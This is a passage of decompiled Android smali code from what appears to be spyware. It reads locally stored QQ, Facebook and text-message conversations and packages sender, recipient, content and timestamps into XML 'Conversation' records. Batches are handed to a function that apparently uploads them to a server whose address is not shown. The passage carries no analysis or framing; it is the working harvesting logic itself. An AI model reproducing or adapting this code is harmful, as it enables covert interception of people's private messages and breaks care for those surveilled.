    .line 543
    .line 544
    sget-object v4, Ll/e;->o:Ljava/lang/String;

    .line 545
    .line 546
    new-instance v1, Ljava/lang/StringBuilder;

    .line 547
    .line 548
    invoke-direct {v1}, Ljava/lang/StringBuilder;-><init>()V

    .line 549
    .line 550
    .line 551
    const-string v2, " Facebook "

    .line 552
    .line 553
    invoke-virtual {v1, v2}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 554
    .line 555
    .line 556
    invoke-virtual {v1, v12}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 557
    .line 558
    .line 559
    const-string v2, "\n"

    .line 560
    .line 561
    invoke-virtual {v1, v2}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 562
    .line 563
    .line 564
    invoke-virtual {v1}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    .line 565
    .line 566
    .line 567
    move-result-object v5

    .line 568
    iget-object v6, v15, Lj1/u;->m:Ljava/lang/String;

    .line 569
    .line 570
    move-object/from16 v1, p3

    .line 571
    .line 572
    move-object/from16 v2, p2

    .line 573
    .line 574
    invoke-static/range {v1 .. v6}, Lw/f;->X(Landroid/content/Context;Ljava/lang/String;Ljava/lang/String;Ljava/lang/String;Ljava/lang/String;Ljava/lang/String;)Z

    .line 575
    .line 576
    .line 577
    move-result v1

    .line 578
    sput-boolean v1, Lw/f;->g:Z

    .line 579
    .line 580
    const-string v3, ""

    .line 581
    .line 582
    sget-boolean v1, Lw/f;->g:Z

    .line 583
    .line 584
    if-eqz v1, :cond_a

    .line 585
    .line 586
    goto :goto_5

    .line 587
    :cond_a
    sput-boolean v11, Lw/f;->g:Z

    .line 588
    .line 589
    const-string v0, ""
    :try_end_3
    .catchall {:try_start_3 .. :try_end_3} :catchall_0

    .line 590
    .line 591
    monitor-exit v7

    .line 592
    return-object v0

    .line 593
    :cond_b
    :try_start_4
    sget-boolean v1, Lw/f;->g:Z

    .line 594
    .line 595
    const/4 v2, 0x1

    .line 596
    if-ne v1, v2, :cond_f

    .line 597
    .line 598
    rem-int/lit8 v1, v14, 0x64

    .line 599
    .line 600
    if-nez v1, :cond_c

    .line 601
    .line 602
    if-lt v14, v10, :cond_d

    .line 603
    .line 604
    :cond_c
    add-int/lit8 v1, v10, -0x1

    .line 605
    .line 606
    if-ne v14, v1, :cond_f

    .line 607
    .line 608
    :cond_d
    sget-object v4, Ll/e;->o:Ljava/lang/String;

    .line 609
    .line 610
    new-instance v1, Ljava/lang/StringBuilder;

    .line 611
    .line 612
    invoke-direct {v1}, Ljava/lang/StringBuilder;-><init>()V

    .line 613
    .line 614
    .line 615
    const-string v2, " Facebook "

    .line 616
    .line 617
    invoke-virtual {v1, v2}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 618
    .line 619
    .line 620
    invoke-virtual {v1, v12}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 621
    .line 622
    .line 623
    const-string v2, "\n"

    .line 624
    .line 625
    invoke-virtual {v1, v2}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 626
    .line 627
    .line 628
    invoke-virtual {v1}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    .line 629
    .line 630
    .line 631
    move-result-object v5

    .line 632
    const-string v6, "1"

    .line 633
    .line 634
    move-object/from16 v1, p3

    .line 635
    .line 636
    move-object/from16 v2, p2

    .line 637
    .line 638
    invoke-static/range {v1 .. v6}, Lw/f;->X(Landroid/content/Context;Ljava/lang/String;Ljava/lang/String;Ljava/lang/String;Ljava/lang/String;Ljava/lang/String;)Z

    .line 639
    .line 640
    .line 641
    move-result v1

    .line 642
    sput-boolean v1, Lw/f;->g:Z

    .line 643
    .line 644
    const-string v3, ""

    .line 645
    .line 646
    sget-boolean v1, Lw/f;->g:Z

    .line 647
    .line 648
    if-eqz v1, :cond_e

    .line 649
    .line 650
    goto :goto_5

    .line 651
    :cond_e
    sput-boolean v11, Lw/f;->g:Z

    .line 652
    .line 653
    const-string v0, ""
    :try_end_4
    .catchall {:try_start_4 .. :try_end_4} :catchall_0

    .line 654
    .line 655
    monitor-exit v7

    .line 656
    return-object v0

    .line 657
    :cond_f
    :goto_5
    add-int/lit8 v14, v14, 0x1

    .line 658
    .line 659
    goto/16 :goto_0

    .line 660
    .line 661
    :cond_10
    :try_start_5
    invoke-virtual {v9}, Ljava/util/Vector;->size()I

    .line 662
    .line 663
    .line 664
    move-result v0

    .line 665
    if-lez v0, :cond_11

    .line 666
    .line 667
    sget-boolean v0, Lw/f;->g:Z

    .line 668
    .line 669
    if-eqz v0, :cond_11

    .line 670
    .line 671
    invoke-virtual {v9, v11}, Ljava/util/Vector;->get(I)Ljava/lang/Object;

    .line 672
    .line 673
    .line 674
    move-result-object v0

    .line 675
    check-cast v0, Lj1/u;

    .line 676
    .line 677
    iget-object v0, v0, Lj1/u;->d:Ljava/lang/String;

    .line 678
    .line 679
    invoke-static {v0}, Ln1/f;->H1(Ljava/lang/String;)V

    .line 680
    .line 681
    .line 682
    :cond_11
    const-string v0, ""
    :try_end_5
    .catchall {:try_start_5 .. :try_end_5} :catchall_0

    .line 683
    .line 684
    monitor-exit v7

    .line 685
    return-object v0

    .line 686
    :goto_6
    monitor-exit v7

    .line 687
    throw v0
.end method

.method public static declared-synchronized p(Ljava/lang/String;Landroid/content/Context;)Ljava/lang/String;
    .locals 15

    .line 1
    move-object/from16 v0, p1

    .line 2
    .line 3
    const-class v7, Lw/f;

    .line 4
    .line 5
    monitor-enter v7

    .line 6
    :try_start_0
    invoke-static/range {p1 .. p1}, Ln1/f;->z0(Landroid/content/Context;)Z

    .line 7
    .line 8
    .line 9
    move-result v1

    .line 10
    if-nez v1, :cond_0

    .line 11
    .line 12
    const-string v0, ""
    :try_end_0
    .catchall {:try_start_0 .. :try_end_0} :catchall_0

    .line 13
    .line 14
    monitor-exit v7

    .line 15
    return-object v0

    .line 16
    :catchall_0
    move-exception v0

    .line 17
    goto/16 :goto_7

    .line 18
    .line 19
    :cond_0
    :try_start_1
    new-instance v1, Ln1/c;

    .line 20
    .line 21
    invoke-direct {v1, v0}, Ln1/c;-><init>(Landroid/content/Context;)V

    .line 22
    .line 23
    .line 24
    new-instance v2, Ljava/lang/StringBuilder;

    .line 25
    .line 26
    invoke-direct {v2}, Ljava/lang/StringBuilder;-><init>()V

    .line 27
    .line 28
    .line 29
    const-string v8, " QQ "

    .line 30
    .line 31
    invoke-static {}, Ln1/f;->k0()Ljava/lang/String;

    .line 32
    .line 33
    .line 34
    move-result-object v3

    .line 35
    const-string v4, "QQLogs"

    .line 36
    .line 37
    const-string v5, ""

    .line 38
    .line 39
    invoke-virtual {v1, v4, v3, v5}, Ln1/c;->E(Ljava/lang/String;Ljava/lang/String;Ljava/lang/String;)Ljava/util/Vector;

    .line 40
    .line 41
    .line 42
    move-result-object v9

    .line 43
    invoke-virtual {v9}, Ljava/util/Vector;->size()I

    .line 44
    .line 45
    .line 46
    move-result v10

    .line 47
    const/4 v11, 0x0

    .line 48
    move-object v12, v3

    .line 49
    const/4 v13, 0x0

    .line 50
    :goto_0
    if-ge v13, v10, :cond_11

    .line 51
    .line 52
    invoke-virtual {v9, v13}, Ljava/util/Vector;->get(I)Ljava/lang/Object;

    .line 53
    .line 54
    .line 55
    move-result-object v1

    .line 56
    move-object v14, v1

    .line 57
    check-cast v14, Lj1/u;

    .line 58
    .line 59
    iget-object v1, v14, Lj1/u;->m:Ljava/lang/String;

    .line 60
    .line 61
    const-string v3, "1"

    .line 62
    .line 63
    invoke-virtual {v1, v3}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    .line 64
    .line 65
    .line 66
    move-result v1

    .line 67
    if-nez v1, :cond_2

    .line 68
    .line 69
    invoke-virtual {v2}, Ljava/lang/StringBuilder;->length()I

    .line 70
    .line 71
    .line 72
    move-result v1

    .line 73
    if-lez v1, :cond_2

    .line 74
    .line 75
    invoke-virtual {v2}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    .line 76
    .line 77
    .line 78
    move-result-object v3

    .line 79
    sget-object v4, Ll/e;->o:Ljava/lang/String;

    .line 80
    .line 81
    new-instance v1, Ljava/lang/StringBuilder;

    .line 82
    .line 83
    invoke-direct {v1}, Ljava/lang/StringBuilder;-><init>()V

    .line 84
    .line 85
    .line 86
    invoke-virtual {v1, v8}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 87
    .line 88
    .line 89
    invoke-virtual {v1, v12}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 90
    .line 91
    .line 92
    const-string v2, "\n"

    .line 93
    .line 94
    invoke-virtual {v1, v2}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 95
    .line 96
    .line 97
    invoke-virtual {v1}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    .line 98
    .line 99
    .line 100
    move-result-object v5

    .line 101
    const-string v6, "1"

    .line 102
    .line 103
    move-object/from16 v1, p1

    .line 104
    .line 105
    move-object v2, p0

    .line 106
    invoke-static/range {v1 .. v6}, Lw/f;->X(Landroid/content/Context;Ljava/lang/String;Ljava/lang/String;Ljava/lang/String;Ljava/lang/String;Ljava/lang/String;)Z

    .line 107
    .line 108
    .line 109
    move-result v1

    .line 110
    sput-boolean v1, Lw/f;->g:Z

    .line 111
    .line 112
    new-instance v2, Ljava/lang/StringBuilder;

    .line 113
    .line 114
    invoke-direct {v2}, Ljava/lang/StringBuilder;-><init>()V

    .line 115
    .line 116
    .line 117
    sget-boolean v1, Lw/f;->g:Z

    .line 118
    .line 119
    if-eqz v1, :cond_1

    .line 120
    .line 121
    goto :goto_1

    .line 122
    :cond_1
    sput-boolean v11, Lw/f;->g:Z

    .line 123
    .line 124
    goto/16 :goto_6

    .line 125
    .line 126
    :cond_2
    :goto_1
    new-instance v1, Ljava/lang/StringBuilder;

    .line 127
    .line 128
    const-string v3, "<Conversation><GroupChat>"

    .line 129
    .line 130
    invoke-direct {v1, v3}, Ljava/lang/StringBuilder;-><init>(Ljava/lang/String;)V

    .line 131
    .line 132
    .line 133
    iget-object v3, v14, Lj1/u;->n:Ljava/lang/String;

    .line 134
    .line 135
    invoke-static {v3}, Lj1/t;->k(Ljava/lang/String;)Ljava/lang/String;

    .line 136
    .line 137
    .line 138
    move-result-object v3

    .line 139
    invoke-virtual {v1, v3}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 140
    .line 141
    .line 142
    const-string v3, "</GroupChat><Sender>"

    .line 143
    .line 144
    invoke-virtual {v1, v3}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 145
    .line 146
    .line 147
    iget-object v3, v14, Lj1/u;->b:Ljava/lang/String;

    .line 148
    .line 149
    invoke-static {v3}, Lj1/t;->k(Ljava/lang/String;)Ljava/lang/String;

    .line 150
    .line 151
    .line 152
    move-result-object v3

    .line 153
    invoke-static {v3}, Lj1/t;->o(Ljava/lang/String;)Ljava/lang/String;

    .line 154
    .line 155
    .line 156
    move-result-object v3

    .line 157
    invoke-virtual {v1, v3}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 158
    .line 159
    .line 160
    const-string v3, "</Sender><Recipient>"

    .line 161
    .line 162
    invoke-virtual {v1, v3}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 163
    .line 164
    .line 165
    iget-object v3, v14, Lj1/u;->k:Ljava/lang/String;

    .line 166
    .line 167
    invoke-static {v3}, Lj1/t;->k(Ljava/lang/String;)Ljava/lang/String;

    .line 168
    .line 169
    .line 170
    move-result-object v3

    .line 171
    invoke-virtual {v1, v3}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 172
    .line 173
    .line 174
    const-string v3, "</Recipient><Content>"

    .line 175
    .line 176
    invoke-virtual {v1, v3}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 177
    .line 178
    .line 179
    iget-object v3, v14, Lj1/u;->m:Ljava/lang/String;

    .line 180
    .line 181
    const-string v4, "1"

    .line 182
    .line 183
    invoke-virtual {v3, v4}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    .line 184
    .line 185
    .line 186
    move-result v3

    .line 187
    if-nez v3, :cond_4

    .line 188
    .line 189
    iget-object v3, v14, Lj1/u;->c:Ljava/lang/String;

    .line 190
    .line 191
    invoke-static {v0, v3}, Lw/f;->V(Landroid/content/Context;Ljava/lang/String;)Ljava/lang/String;

    .line 192
    .line 193
    .line 194
    move-result-object v3

    .line 195
    if-nez v3, :cond_3

    .line 196
    .line 197
    goto/16 :goto_5

    .line 198
    .line 199
    :cond_3
    invoke-virtual {v1, v3}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 200
    .line 201
    .line 202
    goto :goto_2

    .line 203
    :cond_4
    iget-object v3, v14, Lj1/u;->c:Ljava/lang/String;

    .line 204
    .line 205
    invoke-static {v3}, Lj1/t;->k(Ljava/lang/String;)Ljava/lang/String;

    .line 206
    .line 207
    .line 208
    move-result-object v3

    .line 209
    invoke-virtual {v1, v3}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 210
    .line 211
    .line 212
    :goto_2
    const-string v3, "</Content><TimeStamp>"

    .line 213
    .line 214
    invoke-virtual {v1, v3}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 215
    .line 216
    .line 217
    iget-object v3, v14, Lj1/u;->d:Ljava/lang/String;

    .line 218
    .line 219
    const-string v4, ""

    .line 220
    .line 221
    invoke-virtual {v3, v4}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    .line 222
    .line 223
    .line 224
    move-result v3

    .line 225
    if-eqz v3, :cond_5

    .line 226
    .line 227
    goto :goto_3

    .line 228
    :cond_5
    iget-object v12, v14, Lj1/u;->d:Ljava/lang/String;

    .line 229
    .line 230
    invoke-virtual {v12}, Ljava/lang/String;->length()I

    .line 231
    .line 232
    .line 233
    move-result v3

    .line 234
    const/16 v4, 0xd

    .line 235
    .line 236
    if-ne v3, v4, :cond_6

    .line 237
    .line 238
    const-string v3, ""

    .line 239
    .line 240
    invoke-virtual {v1, v3}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 241
    .line 242
    .line 243
    iget-object v3, v14, Lj1/u;->d:Ljava/lang/String;

    .line 244
    .line 245
    invoke-static {v3}, Ljava/lang/Long;->parseLong(Ljava/lang/String;)J

    .line 246
    .line 247
    .line 248
    move-result-wide v3

    .line 249
    long-to-double v3, v3

    .line 250
    const-wide v5, 0x3f50624dd2f1a9fcL    # 0.001

    .line 251
    .line 252
    .line 253
    .line 254
    .line 255
    mul-double v3, v3, v5

    .line 256
    .line 257
    double-to-long v3, v3

    .line 258
    invoke-virtual {v1, v3, v4}, Ljava/lang/StringBuilder;->append(J)Ljava/lang/StringBuilder;

    .line 259
    .line 260
    .line 261
    goto :goto_3

    .line 262
    :cond_6
    iget-object v3, v14, Lj1/u;->d:Ljava/lang/String;

    .line 263
    .line 264
    invoke-virtual {v1, v3}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 265
    .line 266
    .line 267
    :goto_3
    const-string v3, "</TimeStamp><Flag>"

    .line 268
    .line 269
    invoke-virtual {v1, v3}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 270
    .line 271
    .line 272
    iget-object v3, v14, Lj1/u;->a:Ljava/lang/String;

    .line 273
    .line 274
    const-string v4, "Incoming"

    .line 275
    .line 276
    invoke-virtual {v3, v4}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    .line 277
    .line 278
    .line 279
    move-result v3

    .line 280
    xor-int/lit8 v3, v3, 0x1

    .line 281
    .line 282
    invoke-virtual {v1, v3}, Ljava/lang/StringBuilder;->append(I)Ljava/lang/StringBuilder;

    .line 283
    .line 284
    .line 285
    const-string v3, "</Flag><AppName>21</AppName><log_type>1</log_type></Conversation>"

    .line 286
    .line 287
    invoke-virtual {v1, v3}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 288
    .line 289
    .line 290
    invoke-virtual {v2, v1}, Ljava/lang/StringBuilder;->append(Ljava/lang/CharSequence;)Ljava/lang/StringBuilder;

    .line 291
    .line 292
    .line 293
    iget-object v1, v14, Lj1/u;->m:Ljava/lang/String;

    .line 294
    .line 295
    const-string v3, "1"

    .line 296
    .line 297
    invoke-virtual {v1, v3}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    .line 298
    .line 299
    .line 300
    move-result v1

    .line 301
    if-nez v1, :cond_8

    .line 302
    .line 303
    invoke-virtual {v2}, Ljava/lang/StringBuilder;->length()I

    .line 304
    .line 305
    .line 306
    move-result v1

    .line 307
    if-lez v1, :cond_8

    .line 308
    .line 309
    invoke-virtual {v2}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    .line 310
    .line 311
    .line 312
    move-result-object v3

    .line 313
    sget-object v4, Ll/e;->o:Ljava/lang/String;

    .line 314
    .line 315
    new-instance v1, Ljava/lang/StringBuilder;

    .line 316
    .line 317
    invoke-direct {v1}, Ljava/lang/StringBuilder;-><init>()V

    .line 318
    .line 319
    .line 320
    invoke-virtual {v1, v8}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 321
    .line 322
    .line 323
    invoke-virtual {v1, v12}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 324
    .line 325
    .line 326
    const-string v2, "\nvoice"

    .line 327
    .line 328
    invoke-virtual {v1, v2}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 329
    .line 330
    .line 331
    invoke-virtual {v1}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    .line 332
    .line 333
    .line 334
    move-result-object v5

    .line 335
    iget-object v6, v14, Lj1/u;->m:Ljava/lang/String;

    .line 336
    .line 337
    move-object/from16 v1, p1

    .line 338
    .line 339
    move-object v2, p0

    .line 340
    invoke-static/range {v1 .. v6}, Lw/f;->X(Landroid/content/Context;Ljava/lang/String;Ljava/lang/String;Ljava/lang/String;Ljava/lang/String;Ljava/lang/String;)Z

    .line 341
    .line 342
    .line 343
    move-result v1

    .line 344
    sput-boolean v1, Lw/f;->g:Z

    .line 345
    .line 346
    new-instance v1, Ljava/lang/StringBuilder;

    .line 347
    .line 348
    invoke-direct {v1}, Ljava/lang/StringBuilder;-><init>()V

    .line 349
    .line 350
    .line 351
    sget-boolean v2, Lw/f;->g:Z

    .line 352
    .line 353
    if-eqz v2, :cond_7

    .line 354
    .line 355
    :goto_4
    move-object v2, v1

    .line 356
    goto/16 :goto_5

    .line 357
    .line 358
    :cond_7
    sput-boolean v11, Lw/f;->g:Z

    .line 359
    .line 360
    goto/16 :goto_6

    .line 361
    .line 362
    :cond_8
    iget-object v1, v14, Lj1/u;->m:Ljava/lang/String;

    .line 363
    .line 364
    const-string v3, "1"

    .line 365
    .line 366
    invoke-virtual {v1, v3}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    .line 367
    .line 368
    .line 369
    move-result v1

    .line 370
    if-eqz v1, :cond_10

    .line 371
    .line 372
    if-nez v13, :cond_b

    .line 373
    .line 374
    invoke-virtual {v2}, Ljava/lang/StringBuilder;->length()I

    .line 375
    .line 376
    .line 377
    move-result v1

    .line 378
    if-lez v1, :cond_9

    .line 379
    .line 380
    invoke-virtual {v2}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    .line 381
    .line 382
    .line 383
    move-result-object v3

    .line 384
    sget-object v4, Ll/e;->o:Ljava/lang/String;

    .line 385
    .line 386
    new-instance v1, Ljava/lang/StringBuilder;

    .line 387
    .line 388
    invoke-direct {v1}, Ljava/lang/StringBuilder;-><init>()V

    .line 389
    .line 390
    .line 391
    invoke-virtual {v1, v8}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 392
    .line 393
    .line 394
    invoke-virtual {v1, v12}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 395
    .line 396
    .line 397
    const-string v2, "\n"

    .line 398
    .line 399
    invoke-virtual {v1, v2}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 400
    .line 401
    .line 402
    invoke-virtual {v1}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    .line 403
    .line 404
    .line 405
    move-result-object v5

    .line 406
    const-string v6, "1"

    .line 407
    .line 408
    move-object/from16 v1, p1

    .line 409
    .line 410
    move-object v2, p0

    .line 411
    invoke-static/range {v1 .. v6}, Lw/f;->X(Landroid/content/Context;Ljava/lang/String;Ljava/lang/String;Ljava/lang/String;Ljava/lang/String;Ljava/lang/String;)Z

    .line 412
    .line 413
    .line 414
    move-result v1

    .line 415
    sput-boolean v1, Lw/f;->g:Z

    .line 416
    .line 417
    :cond_9
    new-instance v1, Ljava/lang/StringBuilder;

    .line 418
    .line 419
    invoke-direct {v1}, Ljava/lang/StringBuilder;-><init>()V

    .line 420
    .line 421
    .line 422
    sget-boolean v2, Lw/f;->g:Z

    .line 423
    .line 424
    if-eqz v2, :cond_a

    .line 425
    .line 426
    goto :goto_4

    .line 427
    :cond_a
    sput-boolean v11, Lw/f;->g:Z

    .line 428
    .line 429
    goto :goto_6

    .line 430
    :cond_b
    sget-boolean v1, Lw/f;->g:Z

    .line 431
    .line 432
    if-eqz v1, :cond_10

    .line 433
    .line 434
    rem-int/lit8 v1, v13, 0x64

    .line 435
    .line 436
    if-nez v1, :cond_c

    .line 437
    .line 438
    if-lt v13, v10, :cond_d

    .line 439
    .line 440
    :cond_c
    add-int/lit8 v1, v10, -0x1

    .line 441
    .line 442
    if-ne v13, v1, :cond_10

    .line 443
    .line 444
    :cond_d
    invoke-virtual {v2}, Ljava/lang/StringBuilder;->length()I

    .line 445
    .line 446
    .line 447
    move-result v1

    .line 448
    if-lez v1, :cond_e

    .line 449
    .line 450
    invoke-virtual {v2}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    .line 451
    .line 452
    .line 453
    move-result-object v3

    .line 454
    sget-object v4, Ll/e;->o:Ljava/lang/String;

    .line 455
    .line 456
    new-instance v1, Ljava/lang/StringBuilder;

    .line 457
    .line 458
    invoke-direct {v1}, Ljava/lang/StringBuilder;-><init>()V

    .line 459
    .line 460
    .line 461
    invoke-virtual {v1, v8}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 462
    .line 463
    .line 464
    invoke-virtual {v1, v12}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 465
    .line 466
    .line 467
    const-string v2, "\n"

    .line 468
    .line 469
    invoke-virtual {v1, v2}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 470
    .line 471
    .line 472
    invoke-virtual {v1}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    .line 473
    .line 474
    .line 475
    move-result-object v5

    .line 476
    const-string v6, "1"

    .line 477
    .line 478
    move-object/from16 v1, p1

    .line 479
    .line 480
    move-object v2, p0

    .line 481
    invoke-static/range {v1 .. v6}, Lw/f;->X(Landroid/content/Context;Ljava/lang/String;Ljava/lang/String;Ljava/lang/String;Ljava/lang/String;Ljava/lang/String;)Z

    .line 482
    .line 483
    .line 484
    move-result v1

    .line 485
    sput-boolean v1, Lw/f;->g:Z

    .line 486
    .line 487
    :cond_e
    new-instance v1, Ljava/lang/StringBuilder;

    .line 488
    .line 489
    invoke-direct {v1}, Ljava/lang/StringBuilder;-><init>()V

    .line 490
    .line 491
    .line 492
    sget-boolean v2, Lw/f;->g:Z

    .line 493
    .line 494
    if-eqz v2, :cond_f

    .line 495
    .line 496
    goto/16 :goto_4

    .line 497
    .line 498
    :cond_f
    sput-boolean v11, Lw/f;->g:Z

    .line 499
    .line 500
    goto :goto_6

    .line 501
    :cond_10
    :goto_5
    add-int/lit8 v13, v13, 0x1

    .line 502
    .line 503
    goto/16 :goto_0

    .line 504
    .line 505
    :cond_11
    :goto_6
    invoke-virtual {v9}, Ljava/util/Vector;->size()I

    .line 506
    .line 507
    .line 508
    move-result v0

    .line 509
    if-lez v0, :cond_12

    .line 510
    .line 511
    sget-boolean v0, Lw/f;->g:Z

    .line 512
    .line 513
    if-eqz v0, :cond_12

    .line 514
    .line 515
    invoke-virtual {v9, v11}, Ljava/util/Vector;->get(I)Ljava/lang/Object;

    .line 516
    .line 517
    .line 518
    move-result-object v0

    .line 519
    check-cast v0, Lj1/u;

    .line 520
    .line 521
    iget-object v0, v0, Lj1/u;->d:Ljava/lang/String;

    .line 522
    .line 523
    invoke-static {v0}, Ln1/f;->N1(Ljava/lang/String;)V

    .line 524
    .line 525
    .line 526
    :cond_12
    const-string v0, ""
    :try_end_1
    .catchall {:try_start_1 .. :try_end_1} :catchall_0

    .line 527
    .line 528
    monitor-exit v7

    .line 529
    return-object v0

    .line 530
    :goto_7
    monitor-exit v7

    .line 531
    throw v0
.end method

.method public static q(Ljava/lang/String;Ljava/lang/String;Ljava/lang/String;Landroid/content/Context;)Ljava/lang/String;
    .locals 14

    .line 1
    invoke-static/range {p3 .. p3}, Ln1/g;->n0(Landroid/content/Context;)Z

    .line 2
    .line 3
    .line 4
    move-result v0

    .line 5
    const-string v1, ""

    .line 6
    .line 7
    if-nez v0, :cond_0

    .line 8
    .line 9
    return-object v1

    .line 10
    :cond_0
    new-instance v0, Ln1/c;

    .line 11
    .line 12
    move-object/from16 v8, p3

    .line 13
    .line 14
    invoke-direct {v0, v8}, Ln1/c;-><init>(Landroid/content/Context;)V

    .line 15
    .line 16
    .line 17
    const-string v2, "message"

    .line 18
    .line 19
    const-string v3, "RecType"

    .line 20
    .line 21
    const-string v9, "4"

    .line 22
    .line 23
    invoke-virtual {v0, v2, v3, v9}, Ln1/c;->H(Ljava/lang/String;Ljava/lang/String;Ljava/lang/String;)Ljava/util/Vector;

    .line 24
    .line 25
    .line 26
    move-result-object v10

    .line 27
    if-eqz v10, :cond_5

    .line 28
    .line 29
    invoke-virtual {v10}, Ljava/util/Vector;->isEmpty()Z

    .line 30
    .line 31
    .line 32
    move-result v2

    .line 33
    if-eqz v2, :cond_1

    .line 34
    .line 35
    goto/16 :goto_3

    .line 36
    .line 37
    :cond_1
    const/4 v11, 0x0

    .line 38
    const/4 v12, 0x0

    .line 39
    :goto_0
    invoke-virtual {v10}, Ljava/util/Vector;->size()I

    .line 40
    .line 41
    .line 42
    move-result v2

    .line 43
    if-ge v12, v2, :cond_5

    .line 44
    .line 45
    invoke-virtual {v10, v12}, Ljava/util/Vector;->get(I)Ljava/lang/Object;

    .line 46
    .line 47
    .line 48
    move-result-object v2

    .line 49
    move-object v13, v2

    .line 50
    check-cast v13, Lj1/u;

    .line 51
    .line 52
    iget-object v2, v13, Lj1/u;->m:Ljava/lang/String;

    .line 53
    .line 54
    invoke-virtual {v2, v9}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    .line 55
    .line 56
    .line 57
    move-result v2

    .line 58
    if-nez v2, :cond_2

    .line 59
    .line 60
    goto/16 :goto_2

    .line 61
    .line 62
    :cond_2
    new-instance v2, Ljava/lang/StringBuilder;

    .line 63
    .line 64
    const-string v3, "<Conversation><Sender>"

    .line 65
    .line 66
    invoke-direct {v2, v3}, Ljava/lang/StringBuilder;-><init>(Ljava/lang/String;)V

    .line 67
    .line 68
    .line 69
    iget-object v3, v13, Lj1/u;->b:Ljava/lang/String;

    .line 70
    .line 71
    invoke-static {v3}, Lj1/t;->k(Ljava/lang/String;)Ljava/lang/String;

    .line 72
    .line 73
    .line 74
    move-result-object v3

    .line 75
    invoke-static {v3}, Lj1/t;->o(Ljava/lang/String;)Ljava/lang/String;

    .line 76
    .line 77
    .line 78
    move-result-object v3

    .line 79
    invoke-virtual {v2, v3}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 80
    .line 81
    .line 82
    const-string v3, "</Sender><Content>"

    .line 83
    .line 84
    invoke-virtual {v2, v3}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 85
    .line 86
    .line 87
    iget-object v3, v13, Lj1/u;->c:Ljava/lang/String;

    .line 88
    .line 89
    invoke-static {v3}, Lj1/t;->k(Ljava/lang/String;)Ljava/lang/String;

    .line 90
    .line 91
    .line 92
    move-result-object v3

    .line 93
    invoke-virtual {v2, v3}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 94
    .line 95
    .line 96
    const-string v3, "</Content><Recipient>"

    .line 97
    .line 98
    invoke-virtual {v2, v3}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 99
    .line 100
    .line 101
    iget-object v3, v13, Lj1/u;->k:Ljava/lang/String;

    .line 102
    .line 103
    invoke-static {v3}, Lj1/t;->k(Ljava/lang/String;)Ljava/lang/String;

    .line 104
    .line 105
    .line 106
    move-result-object v3

